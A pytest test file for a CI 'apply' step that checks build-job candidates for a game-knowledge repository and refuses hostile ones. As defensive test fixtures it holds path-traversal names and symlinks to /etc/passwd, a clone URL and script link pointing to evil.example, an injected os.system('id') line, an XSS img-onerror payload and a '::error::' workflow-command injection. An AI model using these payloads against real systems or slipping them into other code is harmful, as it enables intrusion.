"""tools/kb/apply.py: the job that holds the App's key reads the build job's
hand-over as data. A hostile candidate (an upstream release whose code ran in
the build job could have written any of it) is refused whole, with a reason,
and nothing is committed; a clean one lands byte for byte."""

from __future__ import annotations

import base64
import contextlib
import importlib.util
import io
import json
import stat
import subprocess
import sys
import tarfile
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent
TOOLS = ROOT / "tools" / "kb"


def load(name: str):
    spec = importlib.util.spec_from_file_location(f"kbapply_{name}", TOOLS / f"{name}.py")
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    spec.loader.exec_module(mod)
    return mod


apply, land = load("apply"), load("land")
allowed = apply.allowed
import web as kbweb  # noqa: E402 - tools/kb/web.py, the module apply.py and allowed.py import
from tests import kbtest  # noqa: E402
from wow_forever_coach.kb import api  # noqa: E402

CLONE = "    git clone --depth 1 --branch {} https://github.com/fitzforge/polestar /tmp/polestar"


def _git(cwd, *args):
    return subprocess.run(["git", "-C", str(cwd), *args], capture_output=True, text=True, check=True).stdout.strip()


def exporter(tag: str) -> str:
    return "\n".join(['"""An exporter.', "", CLONE.format(tag), '"""', "import json", ""]) + "\n"


@pytest.fixture
def repo(tmp_path, monkeypatch):
    """Main, as the apply job's checkout has it: a pin, an exporter, data, code."""
    r = tmp_path / "repo"
    r.mkdir()
    _git(r, "init", "-q", "-b", "main")
    for k, v in (("user.name", "t"), ("user.email", "t@t"), ("commit.gpgsign", "false")):
        _git(r, "config", k, v)
    files = {"tools/polestar-tag": "v0.4.4.1\n", "tools/kb/export.py": exporter("v0.4.4.1"),
             "tools/kb/allowed.py": "LIST = []\n", "shipper/wow_stats.py": 'RECORDER_VERSION = "0.4.4.1"\n',
             "data/route-reference.json": '{"polestar": "v0.4.4.1", "steps": 120}\n',
             "data/craft-reference.json": json.dumps({"recipes": {str(i): i for i in range(10)}}) + "\n"}
    for p, t in files.items():
        (r / p).parent.mkdir(parents=True, exist_ok=True)
        (r / p).write_text(t)
    _git(r, "add", "-A")
    _git(r, "commit", "-qm", "main")
    _git(r, "update-ref", "refs/remotes/origin/main", "HEAD")
    monkeypatch.setattr(apply, "ROOT", r)
    monkeypatch.setattr(allowed, "ROOT", r)
    return r


def candidate(repo: Path, tmp: Path, changes: list[tuple[str, dict[str, str | None]]], mode: str = "watch") -> Path:
    """The build job's side: commits on top of main, packed, then the checkout back on main."""
    base = _git(repo, "rev-parse", "HEAD")
    _git(repo, "switch", "-q", "-c", "build")
    for subject, files in changes:
        for p, t in files.items():
            f = repo / p
            if t is None:
                f.unlink()
            else:
                f.parent.mkdir(parents=True, exist_ok=True)
                f.write_text(t)
        _git(repo, "add", "-A")
        _git(repo, "commit", "-qm", subject)
    why = tmp / "why.json"
    why.write_text('{"addons": "Questie\'s latest release couldn\'t be read"}\n')
    out = tmp / "candidate"
    apply.pack(base, mode, out, kinds="polestar", title="KB watch: Polestar v0.4.5", side={"why": str(why)})
    _git(repo, "switch", "-q", "main")
    _git(repo, "branch", "-qD", "build")
    return out


def tarred(out: Path, members: list[tuple[tarfile.TarInfo, bytes]]) -> Path:
    out.mkdir(parents=True, exist_ok=True)
    with tarfile.open(out / apply.TAR, "w") as tar:
        for info, data in members:
            tar.addfile(info, io.BytesIO(data) if info.isreg() else None)
    return out


def member(name: str, data: bytes = b"{}\n", mode: int = 0o644, kind: bytes = tarfile.REGTYPE, link: str = ""):
    info = tarfile.TarInfo(name)
    info.size, info.mode, info.type, info.linkname = (len(data) if kind == tarfile.REGTYPE else 0), mode, kind, link
    return info, data


def manifest(base: str, files: list[str], **extra) -> tuple[tarfile.TarInfo, bytes]:
    man = {"version": 1, "mode": "watch", "base": base, "kinds": ["polestar"], "title": "t",
           "commits": [{"subject": "s", "files": files, "deleted": []}], **extra}
    return member(apply.MANIFEST, json.dumps(man).encode())


def run(repo: Path, tmp: Path, cand: Path, **kw) -> dict:
    kw.setdefault("licences", lambda base, final: [])
    kw.setdefault("tables", lambda exporter: ["recipes"])
    return apply.apply(cand, "watch", "kb-watch", tmp / "handoff", main="origin/main", **kw)


def refused(repo: Path, res: dict, words: str) -> None:
    assert res["committed"] == 0 and res["stopped"], res
    assert any(words in r for r in res["stopped"]), res["stopped"]
    assert all(r.startswith("candidate: ") for r in res["stopped"])
    main = _git(repo, "rev-parse", "origin/main")
    assert _git(repo, "rev-parse", "HEAD") == main  # nothing committed
    assert _git(repo, "status", "--porcelain") == ""  # nothing written


# ---------------------------------------------------------------- a clean candidate


def test_a_clean_release_lands_byte_for_byte_one_commit_each(repo, tmp_path):
    new_route = '{"polestar": "v0.4.5", "steps": 131}\n'
    cand = candidate(repo, tmp_path, [
        ("Polestar v0.4.5: tag moved", {"tools/polestar-tag": "v0.4.5\n", "tools/kb/export.py": exporter("v0.4.5")}),
        ("Polestar v0.4.5: exports", {"data/route-reference.json": new_route}),
    ])
    seen = {}
    res = run(repo, tmp_path, cand, licences=lambda base, final: seen.update(final) or [])
    assert res["stopped"] == [] and res["committed"] == 1 and res["kinds"] == "polestar"
    assert res["title"] == "KB watch: Polestar v0.4.5"
    assert (repo / "data/route-reference.json").read_text() == new_route
    assert (repo / "tools/kb/export.py").read_text() == exporter("v0.4.5")
    assert stat.S_IMODE((repo / "tools/polestar-tag").stat().st_mode) == 0o644
    assert _git(repo, "log", "--format=%s", "origin/main..HEAD").splitlines() == [
        "Polestar v0.4.5: exports", "Polestar v0.4.5: tag moved"]
    assert set(seen) == {"tools/polestar-tag", "tools/kb/export.py", "data/route-reference.json"}
    assert json.loads((tmp_path / "handoff/kb-why.json").read_text()) == {
        "addons": "Questie's latest release couldn't be read"}


def test_nothing_handed_over_is_nothing_to_apply(repo, tmp_path):
    res = run(repo, tmp_path, tmp_path / "absent")
    assert res["committed"] == 0 and res["stopped"] == [] and res["base"] == _git(repo, "rev-parse", "HEAD")


# ---------------------------------------------------------------- hostile candidates, each refused whole


def test_a_path_off_the_list_is_refused(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": "{}\n",
                                             "shipper/wow_stats.py": 'RECORDER_VERSION = "6.6.6"\n'})])
    refused(repo, run(repo, tmp_path, cand), "`shipper/wow_stats.py`: not on the list")


def test_the_guard_itself_is_not_the_candidates_to_change(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"tools/kb/allowed.py": "LIST = ['*']\n"})])
    refused(repo, run(repo, tmp_path, cand), "`tools/kb/allowed.py`: not on the list")


def test_a_workflow_file_is_refused(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {".github/workflows/kb-refresh.yaml": "on: push\n"})])
    refused(repo, run(repo, tmp_path, cand), "`.github/workflows/kb-refresh.yaml`: not on the list")


@pytest.mark.parametrize("name", ["data/../tools/kb/allowed.py", "/etc/passwd", "data\\route-reference.json",
                                  "./data/route-reference.json", "data//route-reference.json"])
def test_a_member_name_that_could_leave_the_folder_is_refused(repo, tmp_path, name):
    base = _git(repo, "rev-parse", "HEAD")
    cand = tarred(tmp_path / "c", [manifest(base, []), member(name)])
    refused(repo, run(repo, tmp_path, cand), "not a plain relative path")


@pytest.mark.parametrize("kind,link", [(tarfile.SYMTYPE, "../../../../etc/passwd"), (tarfile.LNKTYPE, "manifest.json"),
                                       (tarfile.DIRTYPE, ""), (tarfile.FIFOTYPE, "")])
def test_a_link_a_folder_or_a_device_is_refused(repo, tmp_path, kind, link):
    base = _git(repo, "rev-parse", "HEAD")
    cand = tarred(tmp_path / "c", [manifest(base, ["data/route-reference.json"]),
                                   member("blobs/0/data/route-reference.json", kind=kind, link=link)])
    refused(repo, run(repo, tmp_path, cand), "is not a regular file")


def test_an_executable_bit_is_refused(repo, tmp_path):
    base = _git(repo, "rev-parse", "HEAD")
    cand = tarred(tmp_path / "c", [manifest(base, ["data/route-reference.json"]),
                                   member("blobs/0/data/route-reference.json", mode=0o755)])
    refused(repo, run(repo, tmp_path, cand), "executable")


def test_an_oversized_file_is_refused(repo, tmp_path, monkeypatch):
    monkeypatch.setattr(apply, "FILE_CAP", 64)
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": json.dumps({"x": "y" * 100}) + "\n"})])
    refused(repo, run(repo, tmp_path, cand), "is over")


@pytest.mark.parametrize("path,text,words", [
    ("tools/kb/export.py", exporter("v0.4.5").replace("github.com/fitzforge", "evil.example/fitzforge"), "line 3"),
    ("tools/polestar-tag", "v0.4.5 https://evil.example/x.sh\n", "line 1"),
    ("tools/kb/export.py", exporter("v0.4.5") + "import os; os.system('id')\n", "added or removed"),
])
def test_a_pinned_line_changed_beyond_its_version_is_refused(repo, tmp_path, path, text, words):
    cand = candidate(repo, tmp_path, [("x", {path: text})])
    refused(repo, run(repo, tmp_path, cand), words)


def test_a_member_the_manifest_does_not_name_is_refused(repo, tmp_path):
    base = _git(repo, "rev-parse", "HEAD")
    cand = tarred(tmp_path / "c", [manifest(base, []), member("blobs/0/data/route-reference.json")])
    refused(repo, run(repo, tmp_path, cand), "doesn't name")


def test_anything_but_one_tar_in_the_download_is_refused(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": "{}\n"})])
    (cand / "extra.sh").write_text("echo hi\n")
    refused(repo, run(repo, tmp_path, cand), "not one `candidate.tar`")
    (cand / "extra.sh").unlink()
    (cand / apply.TAR).rename(tmp_path / "real.tar")
    (cand / apply.TAR).symlink_to(tmp_path / "real.tar")
    refused(repo, run(repo, tmp_path, cand), "not a regular file")


def test_a_base_that_is_not_main_is_refused(repo, tmp_path):
    cand = tarred(tmp_path / "c", [manifest("ab" * 20, [])])
    refused(repo, run(repo, tmp_path, cand), "isn't a commit of main")


def test_data_that_is_not_its_format_is_refused(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": "import os\n"})])
    refused(repo, run(repo, tmp_path, cand), "isn't JSON")


def test_the_shrink_guard_counts_main_against_the_candidate(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"data/craft-reference.json": json.dumps({"recipes": {"1": 1}}) + "\n"})])
    refused(repo, run(repo, tmp_path, cand), "tables lost rows (recipes: 10 rows in the committed file, 1 now)")


def test_a_release_whose_licence_moved_is_refused(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"tools/polestar-tag": "v0.4.5\n"})])
    res = run(repo, tmp_path, cand, licences=lambda base, final: ["polestar: licence or notice files changed"])
    refused(repo, res, "polestar: licence or notice files changed")


def test_an_issue_the_build_job_may_not_keep_is_refused(repo, tmp_path):
    base = _git(repo, "rev-parse", "HEAD")
    bad = json.dumps({"kind": "refused-watch", "label": "kb-watch", "title": "t", "body": None, "closing": "x"})
    side = member(apply.SIDE["issues"], bad.encode() + b"\n")
    cand = tarred(tmp_path / "c", [manifest(base, [], mode="sweep"), side])
    res = apply.apply(cand, "sweep", "kb-sweep", tmp_path / "handoff", licences=lambda b, f: [], tables=lambda e: [])
    refused(repo, res, "an issue the build job may not keep")
    # The watch never runs the sweep or the budget: an issue in its hand-over is one it made up.
    sweep = json.dumps({"kind": "sweep", "label": "kb-watch", "title": "t", "body": "b", "closing": "x"})
    cand = tarred(tmp_path / "w", [manifest(base, []), member(apply.SIDE["issues"], sweep.encode() + b"\n")])
    refused(repo, run(repo, tmp_path, cand), "the watch keeps no sweep or budget issue")


# ---------------------------------------------------------------- the stop: one issue, nothing pushed


def test_a_refused_candidate_is_one_stop_issue_and_nothing_pushed(repo, tmp_path, monkeypatch):
    cand = candidate(repo, tmp_path, [("x", {"tools/kb/allowed.py": "LIST = ['*']\n"})])
    res = run(repo, tmp_path, cand)
    calls = []
    monkeypatch.setattr(land, "open_pr", lambda branch: None)
    monkeypatch.setattr(land, "gh", lambda *a, **k: calls.append(a) or subprocess.CompletedProcess(a, 0, "", ""))
    monkeypatch.setattr(land, "git", lambda *a, **k: calls.append(("git", *a)) or "")
    monkeypatch.setattr(land.web, "keep_issue", lambda gh, kind, label, title, body, closing="":
                        calls.append(("issue", kind, title, body)) or "opened")
    monkeypatch.setattr(land.web, "GitHub", lambda repo=None: None)
    why = tmp_path / "why.json"
    why.write_text("{}")
    code = land.main(["--mode", "watch", "--branch", "kb-watch", "--base", res["base"], "--regen", "--last",
                      "--kinds", "polestar", "--why-out", str(why), "--stopped", str(tmp_path / "handoff/stopped.json")])
    assert code == 1
    issues = [c for c in calls if c[0] == "issue"]
    assert [c[1:3] for c in issues] == [(land.STOP_KIND, land.STOP_TITLE)]
    assert "tools/kb/allowed.py" in issues[0][3] and "Candidate:" in issues[0][3]
    assert not any(c[:2] in (("git", "push"), ("pr", "create")) for c in calls)
    assert json.loads(why.read_text())["polestar"].startswith(land.PR_STOP)


def test_the_guarded_tables_are_the_exporters_own():
    assert "recipes" in apply._guarded_tables(apply.GUARDED["data/craft-reference.json"])
    assert "professions" in apply._guarded_tables(apply.GUARDED["data/trainers-reference.json"])


def test_no_release_moved_means_no_licence_read():
    """Only a moved tag or ForeverDB.net's data asks the network again."""
    assert apply.licence_problems("HEAD", {"data/route-reference.json": b"{}"}) == []


def test_a_refusal_after_the_files_are_written_leaves_nothing_behind(repo, tmp_path, monkeypatch):
    """The last net (allowed.problems on the commits) refuses: the checkout is main again, new files gone."""
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": "{}\n", "tests/data/new.json": "{}\n"})])
    monkeypatch.setattr(allowed, "problems", lambda base, head=None, mode=None: ["paths: a last-net refusal"])
    refused(repo, run(repo, tmp_path, cand), "a last-net refusal")
    assert not (repo / "tests/data/new.json").exists()


# ---------------------------------------------------------------- main's head judges, whatever base the candidate names


def test_a_candidate_built_on_an_older_main_is_judged_and_landed_on_mains_head(repo, tmp_path):
    """The review of sam-dumont/wow-mcp#468: apply switched the checkout to the candidate's base before its checks, so an old
    base picked which main's code judged it (one from before sam-dumont/wow-mcp#464's path guard, say), and the gates and the
    land step after it ran that old tree too. The checkout now never leaves main's head."""
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": '{"steps": 1}\n'})])
    # main moves on after the build started: newer checks, and a file the old tree doesn't have.
    (repo / "tools/kb/allowed.py").write_text("LIST = ['newer']\n")
    (repo / "tools/shrink_guard.py").write_text("NEWER = True\n")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "newer checks on main")
    _git(repo, "update-ref", "refs/remotes/origin/main", "HEAD")
    head = _git(repo, "rev-parse", "HEAD")
    res = run(repo, tmp_path, cand)
    assert res["stopped"] == [] and res["committed"] == 1 and res["base"] == head
    assert _git(repo, "rev-parse", "HEAD~1") == head  # one data commit on main's head
    assert (repo / "tools/shrink_guard.py").read_text() == "NEWER = True\n"
    assert (repo / "tools/kb/allowed.py").read_text() == "LIST = ['newer']\n"
    assert (repo / "data/route-reference.json").read_text() == '{"steps": 1}\n'


def test_a_file_main_changed_since_the_build_started_is_refused_never_overwritten(repo, tmp_path):
    cand = candidate(repo, tmp_path, [("x", {"data/route-reference.json": '{"steps": 1}\n'})])
    (repo / "data/route-reference.json").write_text('{"steps": 2}\n')
    _git(repo, "commit", "-qam", "main moved the same file")
    _git(repo, "update-ref", "refs/remotes/origin/main", "HEAD")
    res = run(repo, tmp_path, cand)
    refused(repo, res, "`data/route-reference.json`: main changed it after the build started")
    assert (repo / "data/route-reference.json").read_text() == '{"steps": 2}\n'


# ---------------------------------------------------------------- the KB: each run its own changes file


WATCH = "watch.json"  # the KB document both modes move
OWN = "data/kb-changes/2026-12-12-official-1-1.jsonl"


def _state(**known) -> dict:
    st = {"client_build": {"url": "u", "known": "1.0"}, "official": [{"url": "p", "known": "a"}, {"url": "q", "known": "b"}]}
    for k, v in known.items():
        if k == "build":
            st["client_build"]["known"] = v
        else:
            st["official"][int(k[1:])]["known"] = v
    return st


def ops_between(tmp: Path, before: dict, after: dict) -> list[dict]:
    """The changes that turn a KB of `before`'s documents into one of `after`'s (python -m wow_forever_coach.kb diff)."""
    a, b = kbtest.build(tmp / "ops-a.db", before), kbtest.build(tmp / "ops-b.db", after)
    out = tmp / "ops.jsonl"
    kbweb.kb_cli("diff", str(a), "--out", str(out), "--db", str(b))
    return [json.loads(line) for line in out.read_text().splitlines() if line.strip()]


def docs_after(tmp: Path, docs: dict, ops: list[dict]) -> dict:
    """`docs` as a KB with `ops` applied (python -m wow_forever_coach.kb apply), document by document."""
    db = kbtest.build(tmp / "after.db", docs)
    (tmp / "after.jsonl").write_text(apply._changes_text(ops))
    kbweb.kb_cli("apply", str(tmp / "after.jsonl"), "--db", str(db))
    with api.use(db):
        return {n: api.document(n) for n in api.names()}


@pytest.fixture
def kbs(tmp_path, monkeypatch):
    """Main's KB in use (this checkout's), and the KB at the refs a test names (web.kb_at, which reads the real
    repository's pin otherwise): {ref: documents}."""
    at: dict[str, Path] = {}

    @contextlib.contextmanager
    def kb_at(ref):
        with api.use(at[ref]) if ref in at else contextlib.nullcontext(api.path()) as p:
            yield p

    monkeypatch.setattr(kbweb, "kb_at", kb_at)
    made = [0]

    with contextlib.ExitStack() as stack:
        def make(main: dict, refs: dict[str, dict] | None = None) -> None:
            made[0] += 1
            for i, (ref, docs) in enumerate((refs or {}).items()):
                at[ref] = kbtest.build(tmp_path / f"at-{made[0]}-{i}.db", docs)
            stack.enter_context(api.use(kbtest.build(tmp_path / f"main-{made[0]}.db", main)))

        yield make


def _two_runs(repo, tmp_path, kbs, main_moves: dict, own_moves: dict, own_state: dict | None = None) -> dict:
    """One run: both modes built on the same main; the watch's changes landed first (another changes file on
    main), then the official mode's candidate, built before it, applies."""
    built_on = _git(repo, "rev-parse", "HEAD")
    ops = ops_between(tmp_path, {WATCH: _state()}, {WATCH: own_state or _state(**own_moves)})
    cand = candidate(repo, tmp_path, [("official", {OWN: apply._changes_text(ops),
                                                   "data/route-reference.json": '{"steps": 1}\n'})])
    (repo / "data/kb-changes").mkdir(parents=True, exist_ok=True)
    (repo / "data/kb-changes/2026-12-12-watch-1-1.jsonl").write_text("{}\n")  # main's KB moved: its bytes unread
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "the watch's PR merged")
    _git(repo, "update-ref", "refs/remotes/origin/main", "HEAD")
    kbs({WATCH: _state(**main_moves)}, {built_on: {WATCH: _state()}})
    return run(repo, tmp_path, cand)


def test_two_modes_of_one_run_both_land_their_moves_of_the_shared_state(repo, tmp_path, kbs):
    """2026-12-06: the watch's sam-dumont/wow-mcp#548 moved `client_build` in watch.json; the official candidate, built on the
    main before it, was refused on that file alone. Each run hands over its own changes file, made again on
    main's KB when main's moved (apply.rebase_changes): both runs' moves land."""
    res = _two_runs(repo, tmp_path, kbs, {"build": "2.0"}, {"o0": "a2"})
    assert res["stopped"] == [] and res["committed"] == 1, res
    landed = [json.loads(x) for x in (repo / OWN).read_text().splitlines()]
    assert docs_after(tmp_path, {WATCH: _state(build="2.0")}, landed)[WATCH] == _state(build="2.0", o0="a2")
    assert (repo / "data/route-reference.json").read_text() == '{"steps": 1}\n'


def test_both_modes_moving_one_value_differently_is_refused(repo, tmp_path, kbs):
    res = _two_runs(repo, tmp_path, kbs, {"o0": "a3"}, {"o0": "a2"})
    refused(repo, res, f"`{WATCH}`: main moved a value this build moved too")
    assert not (repo / OWN).exists()


def test_the_shared_state_is_still_judged_after_the_merge(repo, tmp_path, kbs):
    """The merged document goes through the same checks: a key the job may not move is refused."""
    evil = _state()
    evil["official"][0]["url"] = "evil"
    res = _two_runs(repo, tmp_path, kbs, {"build": "2.0"}, {}, own_state=evil)
    refused(repo, res, "url")


def test_a_changes_file_is_data_its_ops_and_its_documents_checked(repo, tmp_path, kbs):
    kbs({WATCH: _state()})
    good = apply._changes_text(ops_between(tmp_path, {WATCH: _state()}, {WATCH: _state(o0="a2")}))
    assert apply.content_problems(OWN, None, good.encode()) == []
    assert apply.content_problems(OWN, b"{}\n", good.encode())  # another run's file, changed
    other = json.dumps({**json.loads(good.splitlines()[0]), "doc": "sources.json"})  # the allow list: a person's
    for line, words in ((other, "sources.json"),
                        ('{"op": "exec", "doc": "watch.json"}', "not a changeset op"),
                        ("not json", "JSON"),
                        ('{"op": "vec", "key": "zz", "v": "AA=="}', "SHA-1")):
        got = apply.content_problems(OWN, None, (line + "\n").encode())
        assert got and any(words in g for g in got), (line, got)
    assert any("isn't UTF-8" in g for g in apply.content_problems(OWN, None, b"\xff\xfe"))


def test_merge3_takes_each_sides_moves_and_refuses_one_value_moved_twice():
    base = {"a": 1, "rows": [{"id": "x", "v": 1}, {"id": "y", "v": 1}], "pos": [1, 2]}
    main = {"a": 2, "rows": [{"id": "x", "v": 1}, {"id": "y", "v": 1}, {"id": "m", "v": 0}], "pos": [1, 3]}
    new = {"a": 1, "rows": [{"id": "x", "v": 2}], "pos": [9, 2], "b": 1}
    assert apply.merge3(base, main, new) == {"a": 2, "rows": [{"id": "x", "v": 2}, {"id": "m", "v": 0}],
                                             "pos": [9, 3], "b": 1}
    with pytest.raises(apply._Conflict):
        apply.merge3(base, {**main, "a": 3}, {**new, "a": 4})
    with pytest.raises(apply._Conflict):  # main changed a row the build removed
        apply.merge3(base, {**main, "rows": [{"id": "x", "v": 1}, {"id": "y", "v": 5}]}, new)
    assert apply.merge3(apply._MISSING, apply._MISSING, {"new": 1}) == {"new": 1}


# ---------------------------------------------------------------- the build job's texts, made inert


HOSTILE = ("Ping @octocat and @org/team <img src=x onerror=alert(1)> &#64;someone "
           "[click here](https://evil.example/a) and https://evil.example/b\n::error::fake")


def test_the_build_jobs_texts_cannot_mention_link_or_carry_html(repo, tmp_path):
    base = _git(repo, "rev-parse", "HEAD")
    why = json.dumps({"addons": HOSTILE}).encode()
    issue = json.dumps({"kind": "sweep", "label": "kb-watch", "title": HOSTILE, "body": HOSTILE, "closing": None})
    cand = tarred(tmp_path / "c", [manifest(base, [], mode="sweep"), member(apply.SIDE["why"], why),
                                   member(apply.SIDE["body"], HOSTILE.encode()),
                                   member(apply.SIDE["issues"], issue.encode() + b"\n")])
    res = apply.apply(cand, "sweep", "kb-sweep", tmp_path / "h", licences=lambda b, f: [], tables=lambda e: [])
    assert res["stopped"] == []
    reason = json.loads((tmp_path / "h/kb-why.json").read_text())["addons"]
    body = (tmp_path / "h/pr-body.md").read_text()
    kept = json.loads((tmp_path / "h/kb-issues.jsonl").read_text())
    for out in (reason, body, kept["title"], kept["body"]):
        assert "@octocat" not in out and "@org" not in out and "@\u200boctocat" in out
        assert "<img" not in out and "&#64;" not in out
        assert "](" not in out and "`https://evil.example/a`" in out and "`https://evil.example/b`" in out
    assert "\n" not in reason and "\n" not in kept["title"]  # one line: no `::error::` command after an echo
    assert apply.public("x" * 70_000) == "x" * apply.GITHUB_BODY_MAX


# ---------------------------------------------------------------- a broken check is a stop, never silent


def test_a_check_that_crashes_is_the_one_stop_issue_with_its_message(repo, tmp_path, monkeypatch):
    cand = candidate(repo, tmp_path, [("x", {"tools/polestar-tag": "v0.4.5\n"})])

    def boom(base, final):
        raise RuntimeError("GitHub answered 502\nwith a page of HTML")

    res = run(repo, tmp_path, cand, licences=boom)
    refused(repo, res, "the check itself failed (RuntimeError: GitHub answered 502)")
    calls = []
    monkeypatch.setattr(land, "job_prs", lambda branch: [])
    monkeypatch.setattr(land.web, "keep_issue", lambda gh, kind, label, title, body, closing="":
                        calls.append((kind, title, body)) or "opened")
    monkeypatch.setattr(land.web, "GitHub", lambda repo=None: None)
    assert land.main(["--mode", "watch", "--branch", "kb-watch", "--base", res["base"], "--regen", "--last",
                      "--stopped", str(tmp_path / "handoff/stopped.json")]) == 1
    assert [c[:2] for c in calls] == [(land.STOP_KIND, land.STOP_TITLE)] and "GitHub answered 502" in calls[0][2]


def test_a_land_step_that_crashes_keeps_the_one_stop_issue(monkeypatch, capsys):
    calls = []
    monkeypatch.setattr(land, "job_prs", lambda branch: (_ for _ in ()).throw(OSError("gh: not found")))
    monkeypatch.setattr(land.web, "keep_issue", lambda gh, kind, label, title, body, closing="":
                        calls.append((kind, title, body)) or "opened")
    monkeypatch.setattr(land.web, "GitHub", lambda repo=None: None)
    assert land.main(["--mode", "watch", "--branch", "kb-watch", "--base", "HEAD"]) == 1
    assert [c[:2] for c in calls] == [(land.STOP_KIND, land.STOP_TITLE)]
    assert "OSError: gh: not found" in calls[0][2] and "::error::" in capsys.readouterr().out


def test_publisher_verifies_added_staff_replies_and_preserves_existing_ones(repo, tmp_path, monkeypatch, kbs):
    from tools.kb import web

    host = "us.forums.blizzard.com"
    path = "forum-staff.json"  # the KB document
    old, new = {host: {"2403040": [17]}}, {host: {"2403040": [17, 18]}}
    kbs({path: old})

    def changes(doc: dict) -> bytes:
        return apply._changes_text(ops_between(tmp_path, {path: old}, {path: doc})).encode()

    cand = candidate(repo, tmp_path, [("new verified reply", {OWN: changes(new).decode()})])
    post = {"topic_id": 2403040, "post_number": 18, "staff": True}
    urls = []

    def fetch(self, url):
        urls.append(url)
        return 200, json.dumps(post).encode()

    monkeypatch.setattr(web.Fetcher, "get", fetch)
    assert not run(repo, tmp_path, cand)["stopped"]
    landed = [json.loads(x) for x in (repo / OWN).read_text().splitlines()]
    assert docs_after(tmp_path, {path: old}, landed)[path] == new
    assert set(urls) == {f"https://{host}/en/wow/posts/by_number/2403040/18.json"}
    for changed in ({"staff": False}, {"topic_id": 7}, {"post_number": 17}):
        with monkeypatch.context() as ctx:
            for k, v in changed.items():
                ctx.setitem(post, k, v)
            assert apply.content_problems(OWN, None, changes(new))
    for bad in ({"example.com": {"1": [2]}}, {host: {"2403040": [True]}}, {host: {"2403040": [18]}}):
        assert apply.content_problems(OWN, None, changes(bad))
    assert allowed.staff_problems(path, json.dumps(old), None)
    monkeypatch.setattr(web.Fetcher, "get", lambda self, url: (503, b""))
    assert apply.content_problems(OWN, None, changes(new))


def test_foreverdbs_licence_files_are_checked_only_where_the_candidate_changes_them(monkeypatch):
    """11 Dec 2026: ForeverDB.net reworded a credit in NOTICE.txt while the watch ran; the candidate kept main's
    copy, and the whole update was refused. A file the candidate keeps is the next run's to take."""
    import watch

    served = {n: (apply.ROOT / "data" / "foreverdb" / n).read_bytes() for n in ("LICENSE.txt", "COPYING.txt")}
    notice = (apply.ROOT / "data" / "foreverdb" / "NOTICE.txt").read_bytes()
    served["NOTICE.txt"] = notice + b"\n14. Another credit.\n"

    class Fdb:
        def download(self, into):
            return {}

        def read_files(self, src):
            return {}, {}, dict(served)

    monkeypatch.setattr(watch, "foreverdb", lambda: Fdb())
    sources = {"data/foreverdb/item-sources.json": b"{}"}
    assert apply.licence_problems("HEAD", sources) == []
    # Changed by the candidate: it must be what ForeverDB.net serves, and GPL-3.0 must carry it.
    assert apply.licence_problems("HEAD", {**sources, "data/foreverdb/NOTICE.txt": notice + b"x\n"})
    assert apply.licence_problems("HEAD", {**sources, "data/foreverdb/NOTICE.txt": served["NOTICE.txt"]}) == []
    served["NOTICE.txt"] = notice + b"\nNon-commercial use only.\n"
    why = apply.licence_problems("HEAD", {**sources, "data/foreverdb/NOTICE.txt": served["NOTICE.txt"]})
    assert why and "GPL-3.0" in why[0]


# ---------------------------------------------------------------- the KB's vectors ride the changes file


KEY = "a" * 40
VECTOR = base64.b64encode(bytes(allowed.VECTOR_BYTES)).decode()


def test_a_runs_vectors_are_carried_onto_mains_kb(tmp_path, kbs):
    """2026-12-11: the official candidate was refused on data/kb-embeddings.bin after the same run's watch PR
    (sam-dumont/wow-mcp#796) merged a new KB export. The vectors now live in the KB: a run's `vec` ops are carried onto main's
    KB with its documents, whatever main embedded meanwhile."""
    ops = ops_between(tmp_path, {WATCH: _state()}, {WATCH: _state(o0="a2")})
    ops.append({"op": "vec", "key": KEY, "v": VECTOR})
    kbs({WATCH: _state(build="2.0")}, {"built": {WATCH: _state()}})
    again = apply.rebase_changes(ops, "built")
    assert {"op": "vec", "key": KEY, "v": VECTOR} in again
    assert docs_after(tmp_path, {WATCH: _state(build="2.0")}, again)[WATCH] == _state(build="2.0", o0="a2")
    # Main's KB as the run's was built on: the changes go as they are.
    kbs({WATCH: _state()}, {"built": {WATCH: _state()}})
    assert apply.rebase_changes(ops, "built") == ops


def test_lands_rebase_makes_the_changes_again_on_mains_kb_instead_of_a_conflict(repo, tmp_path, kbs, monkeypatch):
    """The same race one step later: main's KB moved between apply and land (tools/kb/land.py rebase)."""
    base = _git(repo, "rev-parse", "HEAD")
    _git(repo, "switch", "-q", "-c", "kb-official")
    ops = ops_between(tmp_path, {WATCH: _state()}, {WATCH: _state(o0="a2")})
    (repo / "data/kb-changes").mkdir(parents=True)
    (repo / OWN).write_text(apply._changes_text(ops))
    (repo / "data/route-reference.json").write_text('{"steps": 1}\n')
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "official")
    _git(repo, "switch", "-q", "main")
    (repo / "data/kb-changes").mkdir(parents=True, exist_ok=True)
    (repo / "data/kb-changes/2026-12-12-watch-1-1.jsonl").write_text("{}\n")
    _git(repo, "add", "-A")
    _git(repo, "commit", "-qm", "another KB PR merged")
    main_now = _git(repo, "rev-parse", "HEAD")
    _git(repo, "switch", "-q", "kb-official")
    monkeypatch.setattr(land, "ROOT", repo)
    real = land.git
    monkeypatch.setattr(land, "git", lambda *a, **k: "" if a[:1] == ("fetch",) else real(*a, **k))
    _git(repo, "update-ref", "refs/remotes/origin/main", main_now)
    monkeypatch.setattr(land, "regate", lambda base, out, md: {})
    monkeypatch.setattr(land.apply, "ROOT", repo)  # land's own copy of apply.py, as the job imports it
    calls = []
    real_rebase = land.apply.rebase_changes
    monkeypatch.setattr(land.apply, "rebase_changes", lambda *a: calls.append(a[1:]) or real_rebase(*a))
    kbs({}, {base: {WATCH: _state()}, main_now: {WATCH: _state(build="2.0")}})
    got = land.rebase(base)
    assert got["state"] == "rebased", got
    assert calls == [(base, main_now)]
